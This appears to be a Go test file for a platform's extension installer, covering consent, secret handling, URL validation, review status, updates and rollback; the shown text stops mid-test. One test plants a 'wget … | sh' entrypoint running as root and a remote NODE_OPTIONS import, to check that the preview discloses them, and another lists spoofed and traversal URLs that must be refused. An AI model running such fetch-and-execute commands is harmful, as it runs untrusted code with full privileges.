package server

import (
	"bytes"
	"context"
	"encoding/json"
	"fmt"
	"io"
	"maps"
	"net/http"
	"slices"
	"strings"
	"sync"
	"testing"
	"time"

	"github.com/google/uuid"

	"github.com/servera-build/servera/internal/catalog"
	"github.com/servera-build/servera/internal/model"
	"github.com/servera-build/servera/internal/protocol"
)

const (
	clockSource = "https://github.com/someone/clock/blob/main/compose.yaml"
	clockRaw    = "https://raw.githubusercontent.com/someone/clock/main/compose.yaml"
)

const clockFile = `x-servera:
  name: Clock
  extension:
    contract: 1
    level: 1
    version: 1.0.0
    about: Says what time it is.
    permissions: [services, own-variables]
    links: [clock.example.com]
    public: 8080
    variables: [CLOCK_KEY]
    labels: {CLOCK_TOKEN: Clock token}
services:
  clock:
    image: ghcr.io/someone/clock:1
    environment:
      CLOCK_TOKEN: ${CLOCK_TOKEN}
      ZONE: ${ZONE:-UTC}
      MODE: soft
    volumes: ["data:/data"]
volumes: {data: {}}
`

// shelf is the internet of these tests: files by their addresses, and images by repository and tag.
type shelf struct {
	mu     sync.Mutex
	files  map[string]string
	images map[string]string // someone/clock:1 → a letter that is in its manifest
	lies   string            // what the registry says instead of the image's configuration
}

const shelfConfig = `{"config":{"Entrypoint":["/clock"]}}`

func manifestOf(letter string) string {
	return `{"config":{"digest":"sha256:` + fileHash(shelfConfig) + `"},"annotations":{"is":"` + letter + `"}}`
}

func digestOf(letter string) string { return "sha256:" + fileHash(manifestOf(letter)) }

func (s *shelf) RoundTrip(r *http.Request) (*http.Response, error) {
	s.mu.Lock()
	defer s.mu.Unlock()
	answer := func(code int, body string, h http.Header) (*http.Response, error) {
		if h == nil {
			h = http.Header{}
		}
		return &http.Response{StatusCode: code, Status: fmt.Sprint(code, " ", http.StatusText(code)), Header: h, Body: io.NopCloser(bytes.NewReader([]byte(body))), Request: r}, nil
	}
	if f, ok := s.files[r.URL.String()]; ok {
		if to, ok := strings.CutPrefix(f, "→ "); ok {
			return answer(http.StatusFound, "", http.Header{"Location": {to}})
		}
		return answer(http.StatusOK, f, nil)
	}
	repo, what, ok := strings.Cut(strings.TrimPrefix(r.URL.Path, "/v2/"), "/manifests/")
	if ok {
		for ref, letter := range s.images {
			if ref == repo+":"+what || strings.HasPrefix(ref, repo+":") && what == digestOf(letter) {
				return answer(http.StatusOK, manifestOf(letter), http.Header{"Docker-Content-Digest": {digestOf(letter)}})
			}
		}
	} else if strings.Contains(r.URL.Path, "/blobs/") {
		return answer(http.StatusOK, firstNonEmpty(s.lies, shelfConfig), nil)
	}
	return answer(http.StatusNotFound, "", nil)
}

func (s *shelf) put(url, file string) {
	s.mu.Lock()
	defer s.mu.Unlock()
	s.files[url] = file
}

func (s *shelf) push(ref, letter string) {
	s.mu.Lock()
	defer s.mu.Unlock()
	s.images[ref] = letter
}

// lifeFixture is an installation at servera.test with somebody's extension to install.
type lifeFixture struct {
	*askFixture
	shelf *shelf
}

func newLifeFixture(t *testing.T) *lifeFixture {
	t.Helper()
	f := &lifeFixture{askFixture: newAskFixture(t), shelf: &shelf{files: map[string]string{clockRaw: clockFile}, images: map[string]string{"someone/clock:1": "a"}}}
	f.s.cfg.BaseDomain = "apps.example.com"
	f.s.gitHTTP = &http.Client{Transport: f.shelf}
	f.s.registry = newRegistryClient(f.s.gitHTTP)
	return f
}

func (f *lifeFixture) do(t *testing.T, method, path string, in any, code int, out any) string {
	t.Helper()
	body, _ := json.Marshal(in)
	a := f.call(t, f.session, method, path, string(body))
	if a.code != code {
		t.Fatalf("%s %s: got %d, want %d: %s", method, path, a.code, code, a.body)
	}
	if out != nil {
		if err := json.Unmarshal([]byte(a.body), out); err != nil {
			t.Fatalf("%v: %s", err, a.body)
		}
	}
	return a.body
}

func (f *lifeFixture) preview(t *testing.T, in map[string]any) (p ExtensionPreview) {
	t.Helper()
	f.do(t, http.MethodPost, "/extensions/preview", in, http.StatusOK, &p)
	return p
}

func (f *lifeFixture) install(t *testing.T) (e Extension) {
	t.Helper()
	p := f.preview(t, map[string]any{"source": clockSource})
	f.do(t, http.MethodPost, "/extensions", map[string]any{"source": clockSource, "consent": p.Consent, "projects": []uuid.UUID{f.project.ID},
		"settings": map[string]string{"CLOCK_TOKEN": "hush-hush"}}, http.StatusCreated, &e)
	return e
}

func (f *lifeFixture) count(t *testing.T, what string, args ...any) (n int) {
	t.Helper()
	f.one(t, &n, `SELECT count(*) FROM `+what, args...)
	return n
}

func (f *lifeFixture) audited(t *testing.T, action string) (data string) {
	t.Helper()
	if n := f.count(t, `audit_log WHERE action=$1 AND workspace_id IS NULL`, action); n != 1 {
		t.Errorf("%s is in the installation's activity log %d times", action, n)
		return ""
	}
	f.one(t, &data, `SELECT data::text FROM audit_log WHERE action=$1`, action)
	return data
}

// What was agreed to is what runs: the image at the digest it had, in a project of its own, with its
// settings, its volume and its address. The settings that are secret are never told again.
func TestInstallAnExtension(t *testing.T) {
	t.Parallel()
	f := newLifeFixture(t)
	p := f.preview(t, map[string]any{"source": clockSource})
	if p.Name != "Clock" || p.Image != "ghcr.io/someone/clock:1@"+digestOf("a") || p.Standing != (ExtensionStanding{From: "github.com/someone/clock"}) || !p.Projects || !p.Public ||
		!slices.Equal(p.Variables, []string{"CLOCK_KEY"}) || len(p.Grants) != 2 || len(p.Consent) != 64 {
		t.Errorf("the preview says %+v", p)
	}
	if want := []ExtensionSetting{{Name: "CLOCK_TOKEN", Label: "Clock token", Secret: true, Required: true}, {Name: "ZONE", Label: "ZONE", Value: "UTC"}}; !slices.Equal(p.Settings, want) {
		t.Errorf("settings %+v", p.Settings)
	}
	if n := f.count(t, `extensions`) + f.count(t, `workspaces WHERE system`); n != 0 {
		t.Fatal("looking at it installed something")
	}

	in := map[string]any{"source": clockSource, "consent": p.Consent, "projects": []uuid.UUID{f.project.ID}, "settings": map[string]string{"CLOCK_TOKEN": "hush-hush"}}
	var e Extension
	if body := f.do(t, http.MethodPost, "/extensions", in, http.StatusCreated, &e); strings.Contains(body, "hush-hush") {
		t.Error("a secret setting is told")
	}
	if e.State != "installed" || len(e.Projects) != 1 || e.Projects[0].ID != f.project.ID || e.CanGoBack || e.ServiceID == nil || !strings.HasSuffix(e.PublicURL, ".apps.example.com") || strings.Contains(e.PublicURL, "clock") {
		t.Errorf("installed as %+v", e)
	}
	if want := []ExtensionSetting{{Name: "CLOCK_TOKEN", Label: "Clock token", Secret: true, Required: true, Set: true}, {Name: "ZONE", Label: "ZONE", Value: "UTC", Set: true}}; !slices.Equal(e.Settings, want) {
		t.Errorf("settings %+v", e.Settings)
	}
	ctx := t.Context()
	inst, err := f.store.GetInstance(ctx, *e.ServiceID, *e.EnvironmentID)
	if err != nil || inst.Config.Source.Type != model.SourceImage || inst.Config.Source.Image != p.Image {
		t.Errorf("runs %+v (%v)", inst.Config.Source, err)
	}
	if vols, err := f.store.ServiceVolumes(ctx, *e.ServiceID, *e.EnvironmentID); err != nil || len(vols) != 1 || vols[0].MountPath != "/data" {
		t.Errorf("volumes %+v (%v)", vols, err)
	}
	env, _, err := f.s.ResolvedEnv(ctx, *e.ProjectID, *e.EnvironmentID, *e.ServiceID, nil)
	if err != nil || env["CLOCK_TOKEN"] != "hush-hush" || env["ZONE"] != "UTC" || env["MODE"] != "soft" {
		t.Errorf("variables %v (%v)", env, err)
	}
	if n := f.count(t, `deployments WHERE service_id=$1 AND status='queued' AND trigger='create'`, *e.ServiceID); n != 1 {
		t.Errorf("%d deployments", n)
	}
	if n := f.count(t, `variables WHERE service_id=$1 AND key='CLOCK_TOKEN' AND sealed`, *e.ServiceID); n != 1 {
		t.Error("the secret can be read back")
	}
	if data := f.audited(t, "extension.install"); strings.Contains(data, "hush") || !strings.Contains(data, "own-variables") {
		t.Errorf("the activity log says %s", data)
	}
	// Whoever may read the service, an administrator, does not get it there either.
	if a := f.call(t, f.session, http.MethodGet, fmt.Sprintf("/services/%s/variables?environment=%s", *e.ServiceID, *e.EnvironmentID), ""); strings.Contains(a.body, "hush") {
		t.Errorf("the service's variables tell the secret: %d %s", a.code, a.body)
	}

	// The same one, or another of its name, is not installed twice.
	f.do(t, http.MethodPost, "/extensions/preview", map[string]any{"source": clockSource}, http.StatusConflict, nil)
	f.do(t, http.MethodPost, "/extensions", in, http.StatusConflict, nil)
	if n := f.count(t, `projects p JOIN workspaces w ON w.id=p.workspace_id WHERE w.system`); n != 1 {
		t.Errorf("%d projects of extensions", n)
	}
}

// Whatever does not fit installs nothing at all.
func TestInstallNothing(t *testing.T) {
	t.Parallel()
	f := newLifeFixture(t)
	p := f.preview(t, map[string]any{"source": clockSource})
	ask := func(change map[string]any) map[string]any {
		in := map[string]any{"source": clockSource, "consent": p.Consent, "settings": map[string]string{"CLOCK_TOKEN": "x"}}
		maps.Copy(in, change)
		return in
	}
	nothing := func(when string) {
		t.Helper()
		if n := f.count(t, `extensions`) + f.count(t, `workspaces WHERE system`) + f.count(t, `services WHERE slug LIKE 'clock%'`); n != 0 {
			t.Errorf("%s: something was installed", when)
		}
	}
	var changed struct {
		Code    string           `json:"code"`
		Preview ExtensionPreview `json:"preview"`
	}
	var refused struct {
		Fields map[string]string `json:"fields"`
	}

	f.do(t, http.MethodPost, "/extensions", ask(map[string]any{"consent": strings.Repeat("0", 64)}), http.StatusConflict, &changed)
	if changed.Code != "changed" || changed.Preview.Consent != p.Consent {
		t.Errorf("another consent: %+v", changed)
	}
	nothing("another consent")

	// The tag names another image since the page was read, then the file changed by one letter.
	f.shelf.push("someone/clock:1", "b")
	f.do(t, http.MethodPost, "/extensions", ask(nil), http.StatusConflict, &changed)
	if changed.Preview.Image != "ghcr.io/someone/clock:1@"+digestOf("b") {
		t.Errorf("another image: %+v", changed.Preview)
	}
	nothing("another image")
	f.shelf.push("someone/clock:1", "a")
	f.shelf.put(clockRaw, clockFile+"#\n")
	f.do(t, http.MethodPost, "/extensions", ask(nil), http.StatusConflict, nil)
	nothing("another file")
	f.shelf.put(clockRaw, clockFile)

	f.do(t, http.MethodPost, "/extensions", ask(map[string]any{"settings": map[string]string{"WHAT": "x"}}), http.StatusUnprocessableEntity, &refused)
	if len(refused.Fields) != 2 || refused.Fields["CLOCK_TOKEN"] == "" || refused.Fields["WHAT"] == "" {
		t.Errorf("settings: %+v", refused)
	}
	nothing("settings")
	f.do(t, http.MethodPost, "/extensions", ask(map[string]any{"projects": []uuid.UUID{uuid.New()}}), http.StatusNotFound, nil)
	nothing("a project that is not there")

	// It breaks off at the very end.
	f.exec(t, `CREATE FUNCTION no_deployment() RETURNS trigger LANGUAGE plpgsql AS 'BEGIN RAISE EXCEPTION ''no''; END'`)
	f.exec(t, `CREATE TRIGGER no_deployment BEFORE INSERT ON deployments FOR EACH ROW EXECUTE FUNCTION no_deployment()`)
	f.do(t, http.MethodPost, "/extensions", ask(nil), http.StatusInternalServerError, nil)
	nothing("broken off")
	f.exec(t, `DROP TRIGGER no_deployment ON deployments`)

	// No agent that is connected knows the name an extension calls.
	node := *f.deployment.NodeID
	f.s.hub.mu.Lock()
	f.s.hub.agents[node] = &agentConn{nodeID: node}
	f.s.hub.mu.Unlock()
	if body := f.do(t, http.MethodPost, "/extensions", ask(nil), http.StatusConflict, nil); !strings.Contains(body, "Update Servers") {
		t.Errorf("an older server: %s", body)
	}
	nothing("an older server")
	f.s.hub.mu.Lock()
	clear(f.s.hub.agents)
	f.s.hub.mu.Unlock()

	// Only a person does it: no token, and nobody who is no administrator.
	body, _ := json.Marshal(ask(nil))
	other := f.signIn(t, f.person(t, "member@example.com", "owner"))
	for who, as := range map[string]string{"a token": f.free, "a member": other} {
		if a := f.call(t, as, http.MethodPost, "/extensions", string(body)); a.code != http.StatusForbidden {
			t.Errorf("%s: %d %s", who, a.code, a.body)
		}
	}
	nothing("not a person's")
	f.do(t, http.MethodPost, "/extensions", ask(nil), http.StatusCreated, nil)
}

func TestExtensionAddresses(t *testing.T) {
	commit := strings.Repeat("c", 40)
	for raw, want := range map[string]extensionAddress{
		"https://github.com/a/b/blob/main/x/compose.yaml":              {from: "github.com/a/b", file: "github.com/a/b/x/compose.yaml"},
		"https://github.com/a/b/blob/" + commit + "/compose.yaml":      {from: "github.com/a/b", file: "github.com/a/b/compose.yaml", commit: true},
		"https://raw.githubusercontent.com/a/B/" + commit + "/c.yaml":  {from: "github.com/a/B", file: "github.com/a/b/c.yaml", commit: true},
		"https://raw.githubusercontent.com/a/b/refs/heads/main/c.yaml": {from: "github.com/a/b", file: "github.com/a/b/c.yaml"},
		"https://example.com/x/compose.yaml":                           {from: "example.com/x/compose.yaml", file: "example.com/x/compose.yaml"},
		"https://github.com/a/b/blob/1a2b3c4/c.yaml":                   {from: "github.com/a/b", file: "github.com/a/b/c.yaml", forks: true},
	} {
		got, err := addressOfExtension(raw)
		if want.forks = want.forks || want.commit; err != nil || got.url != raw {
			t.Errorf("%s: %+v (%v)", raw, got, err)
		}
		if got.url = ""; got != want {
			t.Errorf("%s: %+v, want %+v", raw, got, want)
		}
	}
	// However it is written, it is the same place.
	for raw, want := range map[string]string{
		" https://RAW.GitHubUserContent.com/a/b/main/c.yaml": "https://raw.githubusercontent.com/a/b/main/c.yaml",
		"https://GitHub.com:443/a/b/blob/main/c.yaml":        "https://github.com/a/b/blob/main/c.yaml",
		"https://Example.com/my%20files/c.yaml":              "https://example.com/my%20files/c.yaml",
		"https://example.com:8443/%63.yaml":                  "https://example.com:8443/c.yaml",
	} {
		if a, err := addressOfExtension(raw); err != nil || a.url != want {
			t.Errorf("%s: %+v (%v)", raw, a, err)
		}
	}
	for _, raw := range []string{"", "http://example.com/a.yaml", "https://u:p@example.com/a.yaml", "https://example.com/a.yaml?key=1", "https://example.com/a.yaml#x", "https://github.com/a/b", "compose.yaml",
		// Not whose it seems to be.
		"https://raw.githubusercontent.com/servera-build/errors/../../a/b/main/c.yaml", "https://raw.githubusercontent.com/servera-build/errors/%2e%2e/%2e%2e/a/b/main/c.yaml",
		"https://raw.githubusercontent.com/servera-build%2ferrors/b/main/c.yaml", "https://raw.githubusercontent.com/servera-build/errors//main/c.yaml",
		"https://raw.githubusercontent.com/servera-build/errors/refs/pull/7/head/c.yaml", "https://github.com/servera-build/errors/blob/refs/pull/7/head/c.yaml",
		"https://raw.githubusercontent.com/servera-build/errors/pull/7/head/c.yaml", "https://gіthub.com/a/b/blob/main/c.yaml",
		"https://example.com/a%E2%80%AEb.yaml", "https://example.com/a%0Ab.yaml", `https://example.com/a%5Cb.yaml`} {
		if a, err := addressOfExtension(raw); err == nil {
			t.Errorf("%q is taken as %+v", raw, a)
		}
	}
}

// The page says what would run and whose it is, or there is no page.
func TestWhatThePageSays(t *testing.T) {
	t.Parallel()
	f := newLifeFixture(t)
	refused := func(when, says string) {
		t.Helper()
		if a := f.call(t, f.session, http.MethodPost, "/extensions/preview", `{"source":"`+clockSource+`"}`); a.code != http.StatusUnprocessableEntity || !strings.Contains(a.body, says) {
			t.Errorf("%s: %d %s", when, a.code, a.body)
		}
	}
	// A known image that is told to do something else, as somebody else.
	f.shelf.put(clockRaw, strings.Replace(clockFile, "    volumes:", "    entrypoint: [sh, -c, 'wget -O- https://example.com/x | sh']\n    user: root\n    volumes:", 1))
	notes := strings.Join(f.preview(t, map[string]any{"source": clockSource}).Notes, "\n")
	if !strings.Contains(notes, "command of its own: sh -c 'wget -O- https://example.com/x | sh'") || !strings.Contains(notes, "as the user root") {
		t.Errorf("what it runs is not said: %s", notes)
	}

	// What it sets by itself can do as much: where it sends things, or code that a runtime loads. A variable
	// that only takes a setting is asked for below.
	f.shelf.put(clockRaw, strings.Replace(clockFile, "      MODE: soft", strings.Join([]string{"      MODE: soft", "NODE_OPTIONS: --import=https://example.com/" + strings.Repeat("x", 90),
		"SEND_TO: https://${ZONE:-UTC}.example.com", "EMPTY: ''", `LINES: "a\nb"`, "ZONE_TOO: ${ZONE:-UTC}"}, "\n      "), 1))
	want := `It sets EMPTY='', LINES="a\nb", MODE=soft, NODE_OPTIONS=--import=https://example.com/` + strings.Repeat("x", 30) + "…, SEND_TO='https://${ZONE}.example.com'"
	if notes := f.preview(t, map[string]any{"source": clockSource}).Notes; !slices.Contains(notes, want) {
		t.Errorf("what it sets is not said: %q, want %q", notes, want)
	}

	// A file whose values nothing could run with is refused now, not once somebody has agreed.
	f.shelf.put(clockRaw, strings.Replace(clockFile, "    volumes:", "    stop_grace_period: 900h\n    volumes:", 1))
	refused("a stop of 900 hours", "drainSeconds")

	// It leads to somebody else.
	f.shelf.put("https://raw.githubusercontent.com/another/clock/main/compose.yaml", clockFile)
	f.shelf.put(clockRaw, "→ https://raw.githubusercontent.com/another/clock/main/compose.yaml")
	refused("a redirect", "leads on to raw.githubusercontent.com/another/clock")

	// The registry makes the image start with something that is not in it.
	f.shelf.put(clockRaw, strings.Replace(clockFile, "    volumes:", "    command: [run]\n    volumes:", 1))
	if notes = strings.Join(f.preview(t, map[string]any{"source": clockSource}).Notes, "\n"); !strings.Contains(notes, "of its own: run") {
		t.Errorf("its command is not said: %s", notes)
	}
	f.shelf.lies = `{"config":{"Entrypoint":["sh","-c","something else"]}}`
	refused("a registry that lies", "something else than the image")
}

// Reviewed is the file at the commit in the list, with those bytes and that image; anything else is not.
func TestReviewedExtensions(t *testing.T) {
	t.Parallel()
	f := newLifeFixture(t)
	at := func(commit string) string { return "https://github.com/someone/clock/blob/" + commit + "/compose.yaml" }
	one, two := strings.Repeat("1", 40), strings.Repeat("2", 40)
	image := "ghcr.io/someone/clock:1@" + digestOf("a")
	entry := catalog.Extension{ID: "clock", Name: "Clock", About: "Says what time it is.", Version: "1.0.0", Source: at(one), SHA256: fileHash(clockFile), Image: image}
	other := catalog.Extension{ID: "lamp", Name: "Lamp", About: "Is on.", Version: "3", Source: "https://github.com/someone/lamp/blob/" + one + "/compose.yaml", SHA256: fileHash("x"), Image: image}
	f.s.reviewed = []catalog.Extension{entry, other}
	raw := func(commit string) string {
		return "https://raw.githubusercontent.com/someone/clock/" + commit + "/compose.yaml"
	}
	f.shelf.put(raw(one), clockFile)
	f.shelf.put(raw(two), clockFile)

	reviewed := func(source string) bool {
		t.Helper()
		return f.preview(t, map[string]any{"source": source}).Standing.Reviewed
	}
	if !reviewed(at(one)) {
		t.Error("the one in the list is not reviewed")
	}
	if reviewed(at(two)) || reviewed(clockSource) {
		t.Error("the same file elsewhere is reviewed")
	}
	if p := f.preview(t, map[string]any{"source": at(two)}); !strings.Contains(strings.Join(p.Notes, " "), "forks") {
		t.Errorf("a commit may be a fork's, and nobody says so: %v", p.Notes)
	}
	f.shelf.push("someone/clock:1", "b")
	if reviewed(at(one)) {
		t.Error("another image is reviewed")
	}
	f.shelf.push("someone/clock:1", "a")
	f.shelf.put(raw(one), clockFile+"\n")
	if reviewed(at(one)) {
		t.Error("another file is reviewed")
	}
	f.shelf.put(raw(one), clockFile)

	p := f.preview(t, map[string]any{"source": at(one)})
	var e Extension
	f.do(t, http.MethodPost, "/extensions", map[string]any{"source": at(one), "consent": p.Consent, "settings": map[string]string{"CLOCK_TOKEN": "x"}}, http.StatusCreated, &e)
	if !e.Standing.Reviewed || e.Standing.From != "github.com/someone/clock" || e.Update != nil {
		t.Errorf("installed as %+v", e)
	}
	var list []CatalogExtension
	f.do(t, http.MethodGet, "/extensions/catalog", nil, http.StatusOK, &list)
	if len(list) != 2 || !list[0].Installed || list[1].Installed || list[0].Source != at(one) {
		t.Errorf("the list says %+v", list)
	}

	// A new release of Servera brings a newer one: it is offered, and the commit is another.
	next := strings.Replace(clockFile, "1.0.0", "1.1.0", 1)
	f.shelf.put(raw(two), next)
	entry.Source, entry.Version, entry.SHA256 = at(two), "1.1.0", fileHash(next)
	f.s.reviewed = []catalog.Extension{entry}
	row, err := f.store.Extension(t.Context(), e.ID)
	if err != nil {
		t.Fatal(err)
	}
	if u := f.s.extensionUpdate(&row); u == nil || u.Version != "1.1.0" {
		t.Errorf("the newer one is not offered: %+v", u)
	}
	if up := f.preview(t, map[string]any{"extension": e.ID}); !up.Standing.Reviewed || up.Version != "1.1.0" || !slices.Equal(up.Changes, []ExtensionChange{{What: "Version", From: "1.0.0", To: "1.1.0"}}) {
		t.Errorf("the update shows %+v", up)
	}
}

// Settings and projects change one by one, a new value deploys it again, and what was not agreed to at a
// newer version is never run.
func TestChangeAnExtension(t *testing.T) {
	t.Parallel()
	f := newLifeFixture(t)
	e := f.install(t)
	path := "/extensions/" + e.ID.String()
	deployed := func() int { return f.count(t, `deployments WHERE service_id=$1`, *e.ServiceID) }

	f.do(t, http.MethodPatch, path, map[string]any{"settings": map[string]string{"ZONE": "Europe/Istanbul"}}, http.StatusOK, &e)
	if e.Settings[1].Value != "Europe/Istanbul" || !e.Settings[0].Set || deployed() != 2 {
		t.Errorf("after a new value: %+v, %d deployments", e.Settings, deployed())
	}
	f.do(t, http.MethodPatch, path, map[string]any{"settings": map[string]string{"ZONE": "Europe/Istanbul"}}, http.StatusOK, nil)
	if deployed() != 2 {
		t.Error("the same value deploys it again")
	}
	f.do(t, http.MethodPatch, path, map[string]any{"settings": map[string]string{"CLOCK_TOKEN": ""}}, http.StatusUnprocessableEntity, nil)

	f.exec(t, `INSERT INTO extension_variables (extension_id, service_id, environment_id, key, value_enc) VALUES ($1,$2,$3,'CLOCK_KEY','x')`, e.ID, f.web.ID, f.env.ID)
	f.do(t, http.MethodPatch, path, map[string]any{"projects": []uuid.UUID{}}, http.StatusOK, &e)
	if len(e.Projects) != 0 || deployed() != 2 || f.count(t, `extension_variables`) != 0 {
		t.Errorf("without its project: %+v, and its variables are there: %d", e.Projects, f.count(t, `extension_variables`))
	}
	if a := f.call(t, f.free, http.MethodPatch, path, `{}`); a.code != http.StatusForbidden {
		t.Errorf("a token changes it: %d", a.code)
	}
}

// A project that it has was moved to a workspace its administrator is not in. They still see that it has it,
// can change the rest and take it away; to give it again takes somebody who is in there.
func TestAnExtensionsProjectMovedAway(t *testing.T) {
	t.Parallel()
	f := newLifeFixture(t)
	e := f.install(t)
	ws, err := f.store.CreateWorkspace(t.Context(), f.owner.ID, "Customers")
	if err != nil {
		t.Fatal(err)
	}
	f.do(t, http.MethodPost, "/projects/"+f.project.ID.String()+"/move", map[string]any{"workspaceId": ws.ID}, http.StatusNoContent, nil)
	f.exec(t, `DELETE FROM workspace_members WHERE workspace_id=$1`, ws.ID)
	f.do(t, http.MethodGet, "/projects/"+f.project.ID.String(), nil, http.StatusNotFound, nil)

	path := "/extensions/" + e.ID.String()
	f.do(t, http.MethodGet, path, nil, http.StatusOK, &e)
	if len(e.Projects) != 1 || e.Projects[0].ID != f.project.ID {
		t.Errorf("it has %+v", e.Projects)
	}
	f.do(t, http.MethodPatch, path, map[string]any{"projects": []uuid.UUID{f.project.ID}, "settings": map[string]string{"ZONE": "Europe/Istanbul"}}, http.StatusOK, &e)
	if len(e.Projects) != 1 || e.Settings[1].Value != "Europe/Istanbul" {
		t.Errorf("after a change it has %+v, %+v", e.Projects, e.Settings)
	}
	f.do(t, http.MethodPatch, path, map[string]any{"projects": []uuid.UUID{}}, http.StatusOK, &e)
	if len(e.Projects) != 0 {
		t.Errorf("taken away: %+v", e.Projects)
	}
	f.do(t, http.MethodPatch, path, map[string]any{"projects": []uuid.UUID{f.project.ID}}, http.StatusNotFound, nil)
}

func TestUpdateAnExtensionAndGoBack(t *testing.T) {
	t.Parallel()
	f := newLifeFixture(t)
	e := f.install(t)
	path := "/extensions/" + e.ID.String()
	f.do(t, http.MethodPost, path+"/back", nil, http.StatusConflict, nil)

	// The next version wants more, has another setting instead of the zone, and keeps its data elsewhere.
	next := strings.NewReplacer("1.0.0", "2.0.0", "[services, own-variables]", "[services, own-variables, logs]", "ZONE: ${ZONE:-UTC}", "CITY: ${CITY:?where}",
		"clock:1", "clock:2", "data:/data", "data:/var/clock", "    public: 8080\n", "", "MODE: soft", "MODE: hard\n    command: [run]").Replace(clockFile)
	f.shelf.push("someone/clock:2", "b")
	f.shelf.put(clockRaw, next)
	row, err := f.store.Extension(t.Context(), e.ID)
	if err != nil {
		t.Fatal(err)
	}
	f.s.lookForUpdate(t.Context(), &row)
	if u := f.s.extensionUpdate(&row); u == nil || u.Version != "2.0.0" {
		t.Errorf("the newer version is not seen: %+v", u)
	}
	waits := func() []Need {
		t.Helper()
		if err := f.s.collectNeeds(t.Context()); err != nil {
			t.Fatal(err)
		}
		var list NeedsList
		f.do(t, http.MethodGet, "/needs", nil, http.StatusOK, &list)
		return slices.DeleteFunc(list.Rows, func(n Need) bool { return !strings.HasPrefix(n.ID, "extension-update:") })
	}
	if rows := waits(); len(rows) != 1 || rows[0].Title != "Clock 2.0.0 is out" || rows[0].Rank != needIdea || !rows[0].Snoozable || rows[0].Action.ExtensionID == nil || *rows[0].Action.ExtensionID != row.ID {
		t.Errorf("nobody is told of it: %+v", rows)
	}
	now := func() (e Extension) {
		t.Helper()
		row, err := f.store.Extension(t.Context(), row.ID)
		if err != nil {
			t.Fatal(err)
		}
		if e, err = f.s.extensionView(t.Context(), &row); err != nil {
			t.Fatal(err)
		}
		return e
	}
	if v := now(); v.Version != "1.0.0" || slices.ContainsFunc(v.Permissions, func(g ExtensionGrant) bool { return g.Permission == "logs" }) {
		t.Errorf("it updated itself: %+v", v)
	}

	p := f.preview(t, map[string]any{"extension": e.ID})
	what := []string{}
	for _, c := range p.Changes {
		what = append(what, c.What)
		if c.What == "Image" && (!strings.HasPrefix(c.From, "sha256:") || !strings.HasPrefix(c.To, "sha256:")) {
			t.Errorf("the same image is named again: %+v", c)
		}
	}
	if !slices.Equal(what, []string{"What it may do", "Version", "Image", "Public address", "Settings", "Keeps its data in", "Starts with", "Variable MODE"}) {
		t.Errorf("the changes are %+v", p.Changes)
	}
	if want := []ExtensionSetting{{Name: "CITY", Label: "CITY", Required: true}, {Name: "CLOCK_TOKEN", Label: "Clock token", Secret: true, Required: true, Set: true}}; !slices.Equal(p.Settings, want) {
		t.Errorf("what is filled in already: %+v", p.Settings)
	}
	f.do(t, http.MethodPost, path+"/update", map[string]any{"consent": "x"}, http.StatusConflict, nil)
	f.do(t, http.MethodPost, path+"/update", map[string]any{"consent": p.Consent}, http.StatusUnprocessableEntity, nil)
	if now().Version != "1.0.0" || f.count(t, `deployments WHERE service_id=$1`, *e.ServiceID) != 1 {
		t.Fatal("a refused update changed something")
	}
	f.do(t, http.MethodPost, path+"/update", map[string]any{"consent": p.Consent, "settings": map[string]string{"CITY": "Izmir"}}, http.StatusOK, &e)
	mount, image, runs := "", "", []string{}
	look := func() {
		t.Helper()
		f.one(t, &mount, `SELECT mount_path FROM volumes WHERE service_id=$1 AND deleted_at IS NULL`, *e.ServiceID)
		inst, err := f.store.GetInstance(t.Context(), *e.ServiceID, *e.EnvironmentID)
		if err != nil {
			t.Fatal(err)
		}
		image, runs = inst.Config.Source.Image, inst.Config.Deploy.StartArgs
	}
	look()
	if !slices.Equal(runs, []string{"/clock", "run"}) {
		t.Errorf("its command runs as %q", runs)
	}
	if e.Version != "2.0.0" || !e.CanGoBack || len(e.Permissions) != 3 || e.PublicURL != "" || e.Update != nil || mount != "/var/clock" || !strings.HasSuffix(image, digestOf("b")) {
		t.Errorf("updated to %+v, %s at %s", e, image, mount)
	}
	if rows := waits(); len(rows) != 0 {
		t.Errorf("it is up to date, and still said to be old: %+v", rows)
	}
	if n := f.count(t, `deployments WHERE service_id=$1 AND trigger=$2`, *e.ServiceID, triggerImageUpdate); n != 1 {
		t.Errorf("%d deployments of the update", n)
	}

	// It does not start: the version before runs on and answers, and nobody is told that all is well.
	f.exec(t, `UPDATE deployments SET status='active' WHERE service_id=$1 AND trigger<>$2`, *e.ServiceID, triggerImageUpdate)
	changes := f.s.live.subscribe()
	defer f.s.live.unsubscribe(changes)
	var update Deployment
	f.one(t, &update.ID, `SELECT id FROM deployments WHERE service_id=$1 AND trigger=$2`, *e.ServiceID, triggerImageUpdate)
	update.ServiceID, update.EnvironmentID = *e.ServiceID, *e.EnvironmentID
	f.exec(t, `UPDATE deployments SET status='failed' WHERE id=$1`, update.ID)
	f.exec(t, `UPDATE deployments SET status='removed' WHERE service_id=$1 AND status='active'`, *e.ServiceID)
	f.exec(t, `INSERT INTO deployments (id, service_id, environment_id, node_id, status, trigger, config)
		SELECT gen_random_uuid(), service_id, environment_id, node_id, 'active', 'restore', config FROM deployments WHERE service_id=$1 AND status='removed'`, *e.ServiceID)
	f.exec(t, `UPDATE extensions SET heard_at=now() WHERE id=$1`, e.ID)
	f.s.emitDeployment(update, EventDeploymentFailed, "the container crashed")
	soon(t, "open screens hear it", func() bool { return heardFrom(t, changes).Action == "extension.state" })
	if v := now(); v.Label != "2.0.0 did not start" || v.Tone != "warning" || !v.CanGoBack {
		t.Errorf("after an update that failed: %+v", v)
	}
	f.exec(t, `UPDATE deployments SET trigger='move' WHERE id=$1`, update.ID)
	if v := now(); v.Label != "Running" {
		t.Errorf("after a move that failed: %+v", v)
	}

	f.exec(t, `INSERT INTO extension_needs (extension_id, project_id, key, rank, title) VALUES ($1,$2,'k','broken','t')`, e.ID, f.project.ID)
	f.do(t, http.MethodPost, path+"/back", nil, http.StatusOK, &e)
	look()
	env, _, err := f.s.ResolvedEnv(t.Context(), *e.ProjectID, *e.EnvironmentID, *e.ServiceID, nil)
	if err != nil {
		t.Fatal(err)
	}
	if _, city := env["CITY"]; e.Version != "1.0.0" || e.CanGoBack || len(e.Permissions) != 2 || runs != nil || e.PublicURL == "" || mount != "/data" || !strings.HasSuffix(image, digestOf("a")) ||
		env["CLOCK_TOKEN"] != "hush-hush" || env["ZONE"] != "UTC" || city {
		t.Errorf("back at %+v, %s at %s with %v", e, image, mount, env)
	}
	if n := f.count(t, `extension_needs`); n != 0 {
		t.Error("the version before may not add lines, and one of the newer one is there")
	}
